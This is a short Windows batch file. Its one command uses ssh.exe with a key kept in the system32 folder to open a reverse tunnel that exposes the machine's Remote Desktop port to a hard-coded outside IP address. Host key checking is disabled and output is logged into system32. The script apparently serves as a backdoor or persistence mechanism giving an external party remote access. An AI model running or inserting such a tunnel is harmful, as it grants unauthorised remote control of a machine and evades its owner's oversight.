@echo off
ssh.exe -tt -vv -N -i C:\windows\system32\contoso -p 44328 -R 13389:localhost:3389 username@95.217.106.169 -C -o StrictHostKeyChecking=no  >> C:\\windows\\system32\\ssh_tunnel222.log 2>&1
